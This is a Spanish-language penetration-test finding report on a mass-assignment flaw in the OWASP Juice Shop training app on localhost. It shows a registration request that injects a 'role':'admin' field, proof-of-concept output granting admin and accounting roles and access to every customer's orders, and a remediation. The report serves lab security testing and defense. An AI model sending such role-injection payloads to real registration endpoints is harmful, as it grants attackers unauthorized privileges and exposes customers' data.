---
type: finding
target: juice-shop
slug: 06-mass-assignment
class: mass-assignment
owasp: A08:2021 Software and Data Integrity Failures
challenge: Admin Registration
severity: Critical
status: valid
created: 2026-12-22
---

# Registro con rol de administrador

## Resumen
El registro vuelca el JSON recibido en el modelo `User`, incluido el campo `role`, que el formulario nunca envía.

## Ubicación
- **Endpoint:** `POST /api/Users`
- **Parámetro / campo:** role
- **Precondición:** ninguna

## Pasos de reproducción
Con Juice Shop v20.5.0 en `http://localhost:3000`:
```bash
bash Projects/juice-shop/findings/poc/06-mass-assignment.sh
```

Petición clave:
```http
POST /api/Users HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"email":"test-m@lab.local","password":"...","passwordRepeat":"...","role":"admin"}
```

**Payload:**
```text
"role":"admin"
```

## Evidencia
Salida real de la PoC (`evidencia/06-mass-assignment.txt`):
```text
CONTROL alta normal         -> role=customer
ATAQUE  alta con role=admin -> role=admin
SESION  id=41 email=test-m-1797970514@lab.local role=admin
CONTROL pedidos de todos, cuenta normal           -> 403
IMPACTO pedidos de todos, alta con role=accounting -> 200
RETO Admin Registration: RESUELTO
```
- **Caido:** petición 451, 462, registrada en la pestaña Findings.
- Al reproducirlo con `PROXY`, filtra tus peticiones con `req.raw.cont:"wapt-06"`.

## Impacto
Cualquier visitante se asigna el rol que quiera. Con `role=accounting` accede a los pedidos de todos los clientes, que a una cuenta normal le responden 403.

## Qué no funciona
- El mismo registro sin `role` crea un `customer` (control).

## Por qué funciona
La pista está en la respuesta del registro normal: devuelve `role`. Si el servidor muestra un campo que no enviaste, prueba a enviarlo.

## Remediación
Lista blanca de campos de entrada y rol asignado siempre por el servidor.

## Validación
VERDICT: VALID
SEVERITY: Critical
CONFIDENCE: medium
REASONING: Reproducido con peticiones propias, incluido el alta con role=accounting.
